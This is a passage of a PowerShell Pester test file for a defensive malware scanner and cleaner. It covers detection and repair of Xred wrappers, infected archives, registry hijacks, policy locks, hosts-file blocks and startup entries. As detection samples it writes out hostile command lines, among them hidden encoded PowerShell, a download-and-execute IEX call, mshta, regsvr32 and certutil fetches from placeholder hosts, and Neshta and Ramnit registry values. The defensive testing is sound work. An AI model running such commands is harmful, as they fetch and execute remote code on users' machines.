            (Get-FindingCount MALWARE) | Should -Be 1
            @($script:LogLines | Where-Object { $_ -match 'Would restore' }).Count | Should -Be 1
        }
        It 'leaves a program alone when it merely differs from the hidden file' {
            $root = New-Workspace -Fix
            $cache = Join-Path $root '._cache_Program.exe'; New-TestOriginalProgram -Path $cache -Seed 45 -OverlaySize 20000
            $program = Join-Path $root 'Program.exe'; New-TestOriginalProgram -Path $program -Seed 46 -OverlaySize 60000
            $before = Get-Hash $program
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            (Get-Hash $program) | Should -Be $before
            Test-Path $cache | Should -BeTrue
            (Get-FindingCount MALWARE) | Should -Be 0
            (Get-FindingCount REVIEW) | Should -Be 1
            $script:Findings[0].Detail | Should -Match 'not enough to prove it is a wrapper'
        }
        It 'accepts a copy that is nearly, but not exactly, the hidden original' {
            $root = New-Workspace -Fix
            $orig = Join-Path $root 'orig.bin'; New-TestOriginalProgram -Path $orig -Seed 51 -OverlaySize 600000
            $altered = Join-Path $root 'altered.bin'
            $bytes = [System.IO.File]::ReadAllBytes($orig)
            for ($i = 0x88; $i -lt 0x8C; $i++) { $bytes[$i] = [byte]0x5A }          # a header field
            for ($i = 90000; $i -lt 90400; $i++) { $bytes[$i] = [byte]($bytes[$i] -bxor 0xFF) }   # a small region
            [System.IO.File]::WriteAllBytes($altered, $bytes)
            $cache = Join-Path $root '._cache_Program.exe'; Copy-Item $orig $cache
            $program = Join-Path $root 'Program.exe'; New-UnmarkedWrapper -Path $program -InnerPath $altered
            Find-EmbeddedCopy -ContainerPath $program -InnerPath $cache | Should -Be -1
            $sim = Measure-EmbeddedSimilarity -ContainerPath $program -InnerPath $cache
            $sim.Fraction | Should -BeGreaterThan 0.95
            $sim.Fraction | Should -BeLessThan 1
            $sim.Offset | Should -Be (0x400 + 0x200 + 7000)
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            (Get-Hash $program) | Should -Be (Get-Hash $orig)
            Test-Path $cache | Should -BeFalse
            $script:Stats.ERROR | Should -Be 0
        }
        It 'measures no similarity between unrelated programs' {
            $root = New-Workspace
            $a = Join-Path $root 'a.bin'; New-TestOriginalProgram -Path $a -Seed 52 -OverlaySize 200000
            $b = Join-Path $root 'b.bin'; New-TestOriginalProgram -Path $b -Seed 53 -OverlaySize 900000
            (Measure-EmbeddedSimilarity -ContainerPath $b -InnerPath $a).Fraction | Should -Be 0
            (Get-WrapperProof -ProgramPath $b -TwinPath $a).Proven | Should -BeFalse
        }
        It 'does not call two copies of the same file a wrapper' {
            $root = New-Workspace
            $a = Join-Path $root 'a.bin'; New-TestOriginalProgram -Path $a -Seed 54 -OverlaySize 200000
            $b = Join-Path $root 'b.bin'; Copy-Item $a $b
            (Get-WrapperProof -ProgramPath $b -TwinPath $a).Proven | Should -BeFalse
        }
        It 'replaces an unproven program with its hidden original only when told to' {
            $root = New-Workspace -Fix
            $cache = Join-Path $root '._cache_Program.exe'; New-TestOriginalProgram -Path $cache -Seed 55 -OverlaySize 20000
            $program = Join-Path $root 'Program.exe'; New-TestOriginalProgram -Path $program -Seed 56 -OverlaySize 60000
            $good = Get-Hash $cache; $bad = Get-Hash $program
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            (Get-Hash $program) | Should -Be $bad
            @($script:Findings | Where-Object { $_.Detail -match 'PreferHiddenOriginal' }).Count | Should -Be 1

            $script:PreferHidden = $true
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            $script:PreferHidden = $false
            (Get-Hash $program) | Should -Be $good
            Test-Path $cache | Should -BeFalse
            $script:Stats.ERROR | Should -Be 0
            Invoke-Undo -SessionDir $script:Session.Dir
            (Get-Hash $program) | Should -Be $bad
        }
        It 'only says what the override would do in scan mode' {
            $root = New-Workspace
            $cache = Join-Path $root '._cache_Program.exe'; New-TestOriginalProgram -Path $cache -Seed 57 -OverlaySize 20000
            $program = Join-Path $root 'Program.exe'; New-TestOriginalProgram -Path $program -Seed 58 -OverlaySize 60000
            $bad = Get-Hash $program
            $script:PreferHidden = $true
            Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
            $script:PreferHidden = $false
            (Get-Hash $program) | Should -Be $bad
            Test-Path $cache | Should -BeTrue
            @($script:LogLines | Where-Object { $_ -match 'Would restore' }).Count | Should -Be 1
        }
        It 'is explained by -Diagnose' {
            $root = New-Workspace
            $orig = Join-Path $root 'orig.bin'; New-TestOriginalProgram -Path $orig -Seed 47 -OverlaySize 20000
            Copy-Item $orig (Join-Path $root '._cache_Program.exe')
            $program = Join-Path $root 'Program.exe'; New-UnmarkedWrapper -Path $program -InnerPath $orig
            (Get-ProgramDiagnosis -LiteralPath $program) -join "`n" | Should -Match 'PROBLEM: this file contains a complete copy of \._cache_Program\.exe'
        }
    }

    It 'can be pointed at a single file' {
        $root = New-Workspace -Fix
        $o = Join-Path $root 'o.bin'; New-TestOriginalProgram -Path $o
        $p = Join-Path $root 'one.exe'; New-TestXredWrapper -Path $p -OriginalPath $o
        Invoke-FileScan -Roots @($p)
        (Get-Hash $p) | Should -Be (Get-Hash $o)
    }
    It 'checks .dll files only when asked' {
        $root = New-Workspace
        $p = Join-Path $root 'lib.dll'; New-TestPE -Path $p -ExtraSections @('.rmnet')
        Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root)
        $script:Findings.Count | Should -Be 0
        Invoke-FileScan -Roots @($root) -SkipDirectories @($script:Session.Root) -IncludeDll $true
        @($script:Findings | Where-Object { $_.Category -like 'Ramnit*' }).Count | Should -Be 1
    }
}

Describe 'Archives' {
    Context 'Get-ArchiveAssessment (names only)' {
        It 'calls an archive a carrier when a program sits next to its hidden original' {
            $a = Get-ArchiveAssessment @('App/', 'App/readme.txt', 'App/My Tool.exe', 'App/._cache_My Tool.exe', 'App/sub/other.exe')
            $a.Level | Should -Be 'Carrier'
            $a.Pairs | Should -Be @('App/My Tool.exe')
        }
        It 'understands Windows-style names and ignores letter case' {
            $a = Get-ArchiveAssessment @('Suite\Bin\SETUP.EXE', 'Suite\Bin\._CACHE_setup.exe', 'Suite\Bin\two.exe', 'Suite\Bin\._cache_two.exe')
            $a.Level | Should -Be 'Carrier'
            $a.Pairs.Count | Should -Be 2
        }
        It 'calls an archive a carrier when it holds the workbook dropper' {
            (Get-ArchiveAssessment @('Docs/budget.xlsm', 'Docs/~$cache1')).Level | Should -Be 'Carrier'
        }
        It 'reports a hidden original with no program beside it separately' {
            $a = Get-ArchiveAssessment @('App/._cache_tool.exe', 'App/readme.txt', 'Other/tool.exe')
            $a.Level | Should -Be 'CacheOnly'
            $a.Orphans | Should -Be @('App/._cache_tool.exe')
        }
        It 'finds nothing in "<Case>"' -ForEach @(
            @{ Case = 'an ordinary archive'; Names = @('App/tool.exe', 'App/readme.txt', 'App/cache/data.bin') }
            @{ Case = 'macOS companion files'; Names = @('App/cache_tool.exe', '__MACOSX/App/._cache_tool.exe') }
            @{ Case = 'a ._cache_ name that is not a program'; Names = @('App/._cache_notes.txt', 'App/notes.txt') }
            @{ Case = 'a bare prefix'; Names = @('App/._cache_', 'App/._cache_.exe') }
            @{ Case = 'an empty listing'; Names = @() }
        ) {
            (Get-ArchiveAssessment $Names).Level | Should -Be 'Clean'
        }
    }

    Context 'zip archives (read directly)' {
        BeforeAll {
            function New-TestZip {
                param([string]$Path, [string[]]$Names)
                Add-Type -AssemblyName System.IO.Compression -ErrorAction SilentlyContinue
                Add-Type -AssemblyName System.IO.Compression.FileSystem -ErrorAction SilentlyContinue
                $fs = New-Object System.IO.FileStream($Path, [System.IO.FileMode]::Create)
                $zip = New-Object System.IO.Compression.ZipArchive($fs, [System.IO.Compression.ZipArchiveMode]::Create)
                foreach ($n in $Names) { Add-TestZipEntry $zip $n 'x' }
                $zip.Dispose(); $fs.Dispose()
            }
        }
        It 'lists the names inside a zip' {
            $dir = New-Workspace
            $z = Join-Path $dir 'a.zip'; New-TestZip $z @('App/tool.exe', 'App/._cache_tool.exe')
            $r = Get-ArchiveEntryName -LiteralPath $z
            $r.Status | Should -Be 'Ok'
            $r.Names | Should -Contain 'App/._cache_tool.exe'
        }
        It 'says so when a zip cannot be read' {
            $dir = New-Workspace
            $z = Join-Path $dir 'junk.zip'; [System.IO.File]::WriteAllText($z, ('not a zip ' * 50))
            (Get-ArchiveEntryName -LiteralPath $z).Status | Should -Be 'Unreadable'
        }
        It 'reports carriers during a scan and never changes an archive, even with -Fix' {
            $dir = New-Workspace -Fix
            $bad = Join-Path $dir 'pack.zip'; New-TestZip $bad @('App/tool.exe', 'App/._cache_tool.exe', 'App/a.dll')
            $good = Join-Path $dir 'fine.zip'; New-TestZip $good @('App/tool.exe', 'App/a.dll')
            $orphan = Join-Path $dir 'half.zip'; New-TestZip $orphan @('App/._cache_tool.exe')
            $junk = Join-Path $dir 'junk.zip'; [System.IO.File]::WriteAllText($junk, ('not a zip ' * 50))
            $before = Get-Hash $bad
            Invoke-FileScan -Roots @($dir) -SkipDirectories @($script:Session.Root)
            (Get-Hash $bad) | Should -Be $before
            Test-Path $bad | Should -BeTrue
            @($script:Findings | Where-Object { $_.Category -eq 'Archive carries the Xred infection' } | ForEach-Object { $_.Item }) | Should -Be @($bad)
            @($script:Findings | Where-Object { $_.Severity -eq 'REVIEW' } | ForEach-Object { $_.Item }) | Should -Be @($orphan)
            $script:Scan.Archives | Should -Be 4
            $script:Scan.ArchiveCarriers | Should -Be 1
            $script:Scan.ArchivesUnreadable | Should -Be 1
            $script:Stats.FIXED | Should -Be 0
            $script:Stats.ERROR | Should -Be 0
        }
        It 'skips archives when asked to' {
            $dir = New-Workspace
            New-TestZip (Join-Path $dir 'pack.zip') @('App/tool.exe', 'App/._cache_tool.exe')
            Invoke-FileScan -Roots @($dir) -SkipDirectories @($script:Session.Root) -IncludeArchives $false
            $script:Findings.Count | Should -Be 0
            $script:Scan.Archives | Should -Be 0
        }
        It 'can be pointed straight at one archive' {
            $dir = New-Workspace
            $bad = Join-Path $dir 'pack.zip'; New-TestZip $bad @('tool.exe', '._cache_tool.exe')
            Invoke-FileScan -Roots @($bad)
            (Get-FindingCount MALWARE) | Should -Be 1
        }
    }

    Context 'rar and 7z archives (listed by an external tool)' {
        AfterEach { $script:ArchiveListHook = $null }
        It 'counts them as unchecked when no tool is installed' {
            $dir = New-Workspace
            [System.IO.File]::WriteAllText((Join-Path $dir 'a.rar'), 'x'); [System.IO.File]::WriteAllText((Join-Path $dir 'b.7z'), 'x')
            $script:ArchiveListHook = { param($p) @{ Status = 'NoTool'; Names = @() } }
            Invoke-FileScan -Roots @($dir) -SkipDirectories @($script:Session.Root)
            $script:Scan.ArchivesNoTool | Should -Be 2
            $script:Findings.Count | Should -Be 0
        }
        It 'reports a carrier from the listing and lists only the first part of a multi-part rar' {
            $dir = New-Workspace
            foreach ($n in 'set.part1.rar', 'set.part2.rar', 'set.part10.rar', 'single.rar') { [System.IO.File]::WriteAllText((Join-Path $dir $n), 'x') }
            $script:ArchiveListHook = { param($p) @{ Status = 'Ok'; Names = @('Tool\Tool.exe', 'Tool\._cache_Tool.exe') } }
            Invoke-FileScan -Roots @($dir) -SkipDirectories @($script:Session.Root)
            $script:Scan.Archives | Should -Be 2
            $script:Scan.ArchiveCarriers | Should -Be 2
        }
        It 'lists a real 7z archive when 7-Zip is installed' {
            $null = New-Workspace
            $tool = Find-ArchiveTool
            if (-not $tool -or $tool.Kind -ne '7z') { Set-ItResult -Skipped -Because '7-Zip is not installed here'; return }
            $src = Join-Path $TestDrive ('z-' + [Guid]::NewGuid().ToString('N'))
            $app = Join-Path $src 'App'; $null = New-Item -ItemType Directory -Path $app
            New-TestOriginalProgram -Path (Join-Path $app '._cache_My Tool.exe')
            New-TestXredWrapper -Path (Join-Path $app 'My Tool.exe') -OriginalPath (Join-Path $app '._cache_My Tool.exe')
            [System.IO.File]::WriteAllText((Join-Path $app 'readme.txt'), 'hi')
            $archive = Join-Path $TestDrive ('real-' + [Guid]::NewGuid().ToString('N') + '.7z')
            Push-Location -LiteralPath $src
            try { $null = & $tool.Path a $archive 'App' 2>&1 } finally { Pop-Location }
            Test-Path -LiteralPath $archive | Should -BeTrue
            $r = Get-ArchiveEntryName -LiteralPath $archive
            $r.Status | Should -Be 'Ok'
            (Get-ArchiveAssessment $r.Names).Level | Should -Be 'Carrier'
            $locked = Join-Path $TestDrive ('locked-' + [Guid]::NewGuid().ToString('N') + '.7z')
            Push-Location -LiteralPath $src
            try { $null = & $tool.Path a '-pSecret' '-mhe=on' $locked 'App' 2>&1 } finally { Pop-Location }
            (Get-ArchiveEntryName -LiteralPath $locked).Status | Should -Be 'Unreadable'
        }
    }
}

Describe 'Command-line analysis' {
    It 'finds the program in "<Command>"' -ForEach @(
        @{ Command = '"C:\Program Files\Foo Bar\app.exe" -silent'; Expected = 'C:\Program Files\Foo Bar\app.exe' }
        @{ Command = 'C:\ProgramData\Synaptics\Synaptics.exe /run'; Expected = 'C:\ProgramData\Synaptics\Synaptics.exe' }
        @{ Command = 'C:\Program Files\Foo Bar\app.exe /x'; Expected = 'C:\Program Files\Foo Bar\app.exe' }
        @{ Command = 'rundll32.exe shell32.dll,Control_RunDLL'; Expected = 'rundll32.exe' }
        @{ Command = 'explorer.exe'; Expected = 'explorer.exe' }
        @{ Command = 'C:\Windows\system32\userinit.exe,'; Expected = 'C:\Windows\system32\userinit.exe' }
    ) {
        Get-ExeFromCommand $Command | Should -Be $Expected
    }
    It 'returns nothing for an empty command' { Get-ExeFromCommand '' | Should -BeNullOrEmpty }

    It 'is suspicious of "<Command>"' -ForEach @(
        @{ Command = 'powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA' }
        @{ Command = 'powershell -nop -c "IEX (New-Object Net.WebClient).DownloadString(''http://x/y'')"' }
        @{ Command = 'mshta.exe http://example.invalid/a.hta' }
        @{ Command = 'regsvr32 /s /n /u /i:http://example.invalid/x.sct scrobj.dll' }
        @{ Command = 'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)' }
        @{ Command = 'wscript.exe "C:\Users\bob\AppData\Roaming\x.vbs"' }
        @{ Command = 'C:\Users\bob\AppData\Local\Temp\update.exe' }
        @{ Command = 'C:\ProgramData\svchost.exe' }
        @{ Command = '"C:\Users\Public\helper.exe" /start' }
        @{ Command = 'C:\Users\bob\AppData\Roaming\invoice.pdf.exe' }
        @{ Command = 'certutil -urlcache -split -f http://example.invalid/a.exe a.exe' }
    ) {
        @(Get-CommandSuspicion $Command).Count | Should -BeGreaterThan 0
    }
    It 'is not suspicious of "<Command>"' -ForEach @(
        @{ Command = '"C:\Program Files\Windows Defender\MSASCuiL.exe"' }
        @{ Command = 'C:\Windows\system32\svchost.exe -k netsvcs -p' }
        @{ Command = '"C:\Program Files\Synaptics\SynTP\SynTPEnh.exe"' }
        @{ Command = '"C:\Users\bob\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background' }
        @{ Command = 'powershell.exe -File "C:\Scripts\backup.ps1"' }
        @{ Command = 'C:\ProgramData\Vendor\Agent\agent.exe --service' }
        @{ Command = 'explorer.exe' }
        @{ Command = '' }
    ) {
        @(Get-CommandSuspicion $Command).Count | Should -Be 0
    }

    It 'never throws on a command full of odd characters: <Command>' -ForEach @(
        @{ Command = 'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)' }
        @{ Command = '"C:\a<b>|c?.exe" /x' }
        @{ Command = 'cmd /c "echo hi > C:\x|y*.txt" & "D:\q?.exe"' }
        @{ Command = '"' }
        @{ Command = 'C:\Program Files\A "B" C\d.exe' }
        @{ Command = '|<>*?:"' }
    ) {
        { Get-AutostartAssessment $Command } | Should -Not -Throw
        { Get-CommandSuspicion $Command } | Should -Not -Throw
        { Resolve-ProgramPath $Command } | Should -Not -Throw
    }
    It 'checks paths and extensions without ever throwing' {
        Test-VHPath 'C:\a"b<c>|d' | Should -BeFalse
        Test-VHPath '' | Should -BeFalse
        Test-VHPath $TestDrive -Container | Should -BeTrue
        Test-VHPath $TestDrive -Leaf | Should -BeFalse
        Get-VHExtension 'C:\x\Thing.EXE' | Should -Be '.exe'
        Get-VHExtension 'C:\x.y\noext' | Should -Be ''
        Get-VHExtension 'a"b<c>.scr' | Should -Be '.scr'
        Join-VHPath 'C:\Windows' 'System32' | Should -Match '^C:\\Windows.System32$'
        Join-VHPath 'C:' 'VirusHunter' | Should -Be 'C:\VirusHunter'
        Join-VHPath 'C:\' 'VirusHunter' | Should -Be 'C:\VirusHunter'
        Join-VHPath 'd:' 'a\b.exe' | Should -Be 'd:\a\b.exe'
        Join-VHPath 'Z:\not there' 'a"b|c.exe' | Should -Match 'a"b\|c\.exe$'
    }

    It 'knows the worm''s install paths' {
        Test-XredInstallPath 'C:\ProgramData\Synaptics\Synaptics.exe' | Should -BeTrue
        Test-XredInstallPath 'C:\Windows\SysWOW64\Synaptics\Synaptics.exe' | Should -BeTrue
        Test-XredInstallPath 'C:\Program Files\Synaptics\SynTP\SynTPEnh.exe' | Should -BeFalse
        Test-XredInstallPath '' | Should -BeFalse
    }

    Context 'Get-AutostartAssessment' {
        BeforeAll { $dir = New-Workspace }
        It 'rates a command that starts an infected file as Malware' {
            $o = Join-Path $dir 'o.bin'; New-TestOriginalProgram -Path $o
            $p = Join-Path $dir 'bad app.exe'; New-TestXredWrapper -Path $p -OriginalPath $o
            (Get-AutostartAssessment ('"{0}" /auto' -f $p)).Level | Should -Be 'Malware'
        }
        It 'rates a leftover entry for the worm as Malware even though the file is gone' {
            (Get-AutostartAssessment 'C:\ProgramData\Synaptics\Synaptics.exe').Level | Should -Be 'Malware'
        }
        It 'rates a clean existing program as Ok' {
            $p = Join-Path (New-NeutralDir) 'good.exe'; New-TestOriginalProgram -Path $p
            (Get-AutostartAssessment ('"{0}"' -f $p)).Level | Should -Be 'Ok'
        }
        It 'rates a missing program as Dead' {
            (Get-AutostartAssessment '"C:\Program Files\Removed App\app.exe" /tray').Level | Should -Be 'Dead'
        }
        It 'rates an encoded PowerShell command as Suspicious' {
            (Get-AutostartAssessment 'powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA').Level | Should -Be 'Suspicious'
        }
    }
}

Describe 'Test-HostsLineIsMalicious' {
    It 'flags "<Line>"' -ForEach @(
        @{ Line = '0.0.0.0 www.avast.com' }
        @{ Line = '127.0.0.1 windowsupdate.com download.windowsupdate.com' }
        @{ Line = '127.0.0.1   www.malwarebytes.com   # added by updater' }
        @{ Line = '::1 definitionupdates.microsoft.com' }
    ) { Test-HostsLineIsMalicious $Line | Should -BeTrue }

    It 'keeps "<Line>"' -ForEach @(
        @{ Line = '# 0.0.0.0 www.avast.com (disabled)' }
        @{ Line = '192.168.1.10 mynas' }
        @{ Line = '127.0.0.1 localhost' }
        @{ Line = '' }
        @{ Line = '0.0.0.0' }
        @{ Line = '13.107.4.50 windowsupdate.com' }
        @{ Line = '0.0.0.0 vortex.data.microsoft.com' }
        @{ Line = '0.0.0.0 ads.example.com' }
        @{ Line = '0.0.0.0 notavast.com' }
    ) { Test-HostsLineIsMalicious $Line | Should -BeFalse }
}

Describe 'Registry checks (in-memory registry)' {
    BeforeEach {
        $dir = New-Workspace -Fix
        $reg = New-FakeRegistry
        $script:RegHook = $reg
        $user = 'HKU\S-1-5-21-1111-2222-3333-1001'
        Set-FakeRegValue $reg "$user\Software" 'placeholder' 1
    }
    AfterEach { $script:RegHook = $null }

    Context 'how program files are started' {
        It 'reports nothing when the defaults are in place' {
            Add-HealthyAssociations $reg
            Invoke-AssociationCheck
            $script:Findings.Count | Should -Be 0
        }
        It 'repairs the Neshta hijack of exefile' {
            Add-HealthyAssociations $reg
            $key = 'HKLM\SOFTWARE\Classes\exefile\shell\open\command'
            Set-FakeRegValue $reg $key '' 'C:\Windows\svchost.com "%1" %*'
            Invoke-AssociationCheck
            (Get-FindingCount BLOCKER) | Should -Be 1
            $script:Findings[0].Detail | Should -Match 'Neshta'
            Get-RegValue $key '' | Should -Be '"%1" %*'
            $reg.Backups | Should -Contain $key
        }
        It 'repairs a wrong file type and a missing command' {
            Add-HealthyAssociations $reg
            Set-FakeRegValue $reg 'HKLM\SOFTWARE\Classes\.exe' '' 'txtfile'
            & $reg.RemoveKey 'HKLM\SOFTWARE\Classes\batfile'
            Invoke-AssociationCheck
            Get-RegValue 'HKLM\SOFTWARE\Classes\.exe' '' | Should -Be 'exefile'
            Get-RegValue 'HKLM\SOFTWARE\Classes\batfile\shell\open\command' '' | Should -Be '"%1" %*'
        }
        It 'removes per-user overrides and a UserChoice for .exe' {
            Add-HealthyAssociations $reg
            Set-FakeRegValue $reg "$user\Software\Classes\.exe" '' 'secfile'
            Set-FakeRegValue $reg "$user\Software\Classes\exefile\shell\open\command" '' '"C:\Users\x\AppData\Local\abc.exe" -a "%1" %*'
            $choice = "$user\Software\Microsoft\Windows\CurrentVersion\Explorer\FileExts\.exe\UserChoice"
            Set-FakeRegValue $reg $choice 'ProgId' 'Applications\notepad.exe'
            Invoke-AssociationCheck
            (Get-FindingCount BLOCKER) | Should -Be 3
            Test-RegKey "$user\Software\Classes\.exe" | Should -BeFalse
            Test-RegKey "$user\Software\Classes\exefile" | Should -BeFalse
            Test-RegKey $choice | Should -BeFalse
            Get-RegValue 'HKLM\SOFTWARE\Classes\exefile\shell\open\command' '' | Should -Be '"%1" %*'
        }
        It 'only reports when -Fix is off' {
            $script:Session.Fix = $false
            Add-HealthyAssociations $reg
            $key = 'HKLM\SOFTWARE\Classes\exefile\shell\open\command'
            Set-FakeRegValue $reg $key '' 'C:\Windows\svchost.com "%1" %*'
            Invoke-AssociationCheck
            Get-RegValue $key '' | Should -Be 'C:\Windows\svchost.com "%1" %*'
            $script:Stats.WOULD | Should -Be 1
            $reg.Backups.Count | Should -Be 0
        }
    }

    Context 'Image File Execution Options' {
        BeforeEach { $ifeo = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options' }
        It 'removes a debugger entry that points at nothing' {
            Set-FakeRegValue $reg "$ifeo\myapp.exe" 'Debugger' 'C:\Users\x\AppData\Roaming\gone\blocker.exe'
            Set-FakeRegValue $reg "$ifeo\other.exe" 'MitigationOptions' 256
            Invoke-IfeoCheck
            (Get-FindingCount BLOCKER) | Should -Be 1
            Get-RegValue "$ifeo\myapp.exe" 'Debugger' | Should -BeNullOrEmpty
            Get-RegValue "$ifeo\other.exe" 'MitigationOptions' | Should -Be 256
        }
        It 'removes a debugger entry that starts an infected file' {
            $o = Join-Path $dir 'o.bin'; New-TestOriginalProgram -Path $o
            $bad = Join-Path $dir 'dbg.exe'; New-TestXredWrapper -Path $bad -OriginalPath $o
            Set-FakeRegValue $reg "$ifeo\taskmgr.exe" 'Debugger' ('"{0}"' -f $bad)
            Invoke-IfeoCheck
            (Get-FindingCount MALWARE) | Should -Be 1
            Get-RegValue "$ifeo\taskmgr.exe" 'Debugger' | Should -BeNullOrEmpty
        }
        It 'leaves a known debugger alone and only flags an unknown one for review' {
            $known = Join-Path $dir 'vsjitdebugger.exe'; New-TestOriginalProgram -Path $known
            $unknown = Join-Path $dir 'redirect.exe'; New-TestOriginalProgram -Path $unknown
            Set-FakeRegValue $reg "$ifeo\a.exe" 'Debugger' ('"{0}" -p %ld' -f $known)
            Set-FakeRegValue $reg "$ifeo\b.exe" 'Debugger' ('"{0}"' -f $unknown)
            Invoke-IfeoCheck
            (Get-FindingCount REVIEW) | Should -Be 1
            (Get-FindingCount BLOCKER) | Should -Be 0
            Get-RegValue "$ifeo\a.exe" 'Debugger' | Should -Not -BeNullOrEmpty
            Get-RegValue "$ifeo\b.exe" 'Debugger' | Should -Not -BeNullOrEmpty
        }
    }

    Context 'policy locks' {
        It 'removes Task Manager / Registry Editor / DisallowRun locks and names the blocked programs' {
            $sys = "$user\Software\Microsoft\Windows\CurrentVersion\Policies\System"
            $exp = "$user\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer"
            Set-FakeRegValue $reg $sys 'DisableTaskMgr' 1
            Set-FakeRegValue $reg $sys 'DisableRegistryTools' 1
            Set-FakeRegValue $reg $sys 'EnableLUA' 1
            Set-FakeRegValue $reg $exp 'DisallowRun' 1
            Set-FakeRegValue $reg "$exp\DisallowRun" '1' 'mbam.exe'
            Set-FakeRegValue $reg "$exp\DisallowRun" '2' 'msert.exe'
            Set-FakeRegValue $reg 'HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' 'NoDriveTypeAutoRun' 255
            Invoke-PolicyLockCheck
            (Get-FindingCount BLOCKER) | Should -Be 3
            $detail = @($script:Findings | Where-Object { $_.Item -like '*DisallowRun*' })[0].Detail
            $detail | Should -Match 'mbam\.exe'
            $detail | Should -Match 'msert\.exe'
            Get-RegValue $sys 'DisableTaskMgr' | Should -BeNullOrEmpty
            Get-RegValue $sys 'DisableRegistryTools' | Should -BeNullOrEmpty
            Get-RegValue $exp 'DisallowRun' | Should -BeNullOrEmpty
            Get-RegValue $sys 'EnableLUA' | Should -Be 1
            Get-RegValue 'HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' 'NoDriveTypeAutoRun' | Should -Be 255
        }
        It 'ignores a policy value that is switched off' {
            Set-FakeRegValue $reg "$user\Software\Microsoft\Windows\CurrentVersion\Policies\System" 'DisableTaskMgr' 0
            Invoke-PolicyLockCheck
            $script:Findings.Count | Should -Be 0
        }
        It 'lists software-restriction path rules for review without changing them' {
            $rule = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\Safer\CodeIdentifiers\0\Paths\{11111111-2222-3333-4444-555555555555}'
            Set-FakeRegValue $reg $rule 'ItemData' 'C:\Program Files\Malwarebytes'
            Invoke-PolicyLockCheck
            (Get-FindingCount REVIEW) | Should -Be 1
            Get-RegValue $rule 'ItemData' | Should -Be 'C:\Program Files\Malwarebytes'
        }
    }

    Context 'startup entries' {
        It 'removes confirmed-malware entries and leaves the rest' {
            $run = "$user\Software\Microsoft\Windows\CurrentVersion\Run"
            $hklm = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
            $o = Join-Path $dir 'o.bin'; New-TestOriginalProgram -Path $o
            $bad = Join-Path $dir 'updater.exe'; New-TestXredWrapper -Path $bad -OriginalPath $o
            $good = Join-Path (New-NeutralDir) 'good.exe'; New-TestOriginalProgram -Path $good
            Set-FakeRegValue $reg $run 'Synaptics Pointing Device Driver' 'C:\ProgramData\Synaptics\Synaptics.exe'
            Set-FakeRegValue $reg $run 'Updater' ('"{0}" /bg' -f $bad)
            Set-FakeRegValue $reg $run 'Good' ('"{0}"' -f $good)
            Set-FakeRegValue $reg $run 'Loader' 'powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'
            Set-FakeRegValue $reg $hklm 'Dead' '"C:\Program Files\Removed App\tray.exe"'
            Set-FakeRegValue $reg "$user\Software\Microsoft\Windows\CurrentVersion\RunNotification" 'StartupTNotiSynaptics Pointing Device Driver' 1
            Invoke-RunKeyCheck
            (Get-FindingCount MALWARE) | Should -Be 3
            (Get-FindingCount REVIEW) | Should -Be 1
            $names = @(Get-RegValueName $run)
            $names | Should -Not -Contain 'Synaptics Pointing Device Driver'
            $names | Should -Not -Contain 'Updater'
            $names | Should -Contain 'Good'
            $names | Should -Contain 'Loader'
            Get-RegValue $hklm 'Dead' | Should -Not -BeNullOrEmpty
            @(Get-RegValueName "$user\Software\Microsoft\Windows\CurrentVersion\RunNotification").Count | Should -Be 0
        }
        It 'does not touch a genuine Synaptics driver entry' {
            $run = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
            $real = Join-Path (New-NeutralDir) 'SynTPEnh.exe'; New-TestOriginalProgram -Path $real
            Set-FakeRegValue $reg $run 'SynTPEnh' ('"{0}"' -f $real)
            Invoke-RunKeyCheck
            $script:Findings.Count | Should -Be 0
            Get-RegValue $run 'SynTPEnh' | Should -Not -BeNullOrEmpty
        }
    }

    Context 'Windows sign-in settings' {
        BeforeEach { $wl = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' }
        It 'accepts the defaults' {
            Set-FakeRegValue $reg $wl 'Shell' 'explorer.exe'
            Set-FakeRegValue $reg $wl 'Userinit' ((Get-WindowsDirectory) + '\system32\userinit.exe,')
            Invoke-WinlogonCheck
            $script:Findings.Count | Should -Be 0
        }
        It 'resets Userinit when an extra program has been appended (Ramnit style)' {
            $win = Get-WindowsDirectory
            Set-FakeRegValue $reg $wl 'Userinit' "$win\system32\userinit.exe,,C:\Program Files\Microsoft\DesktopLayer.exe"
            Invoke-WinlogonCheck
            (Get-FindingCount MALWARE) | Should -Be 1
            Get-RegValue $wl 'Userinit' | Should -Be "$win\system32\userinit.exe,"
        }
        It 'flags, but does not change, a custom shell that exists' {
            $shell = Join-Path $dir 'kiosk.exe'; New-TestOriginalProgram -Path $shell
            Set-FakeRegValue $reg $wl 'Shell' ('"{0}"' -f $shell)
            Invoke-WinlogonCheck
            (Get-FindingCount REVIEW) | Should -Be 1
            Get-RegValue $wl 'Shell' | Should -Be ('"{0}"' -f $shell)
        }
    }

    Context 'security settings' {
        It 'resets lowered Office macro security' {
            $sec = "$user\Software\Microsoft\Office\16.0\Excel\Security"
            Set-FakeRegValue $reg $sec 'AccessVBOM' 1
            Set-FakeRegValue $reg $sec 'VBAWarnings' 1
            Set-FakeRegValue $reg "$user\Software\Microsoft\Office\16.0\Word\Security" 'VBAWarnings' 2
            Invoke-OfficeCheck
            (Get-FindingCount WEAKENED) | Should -Be 2
            Get-RegValue $sec 'AccessVBOM' | Should -Be 0
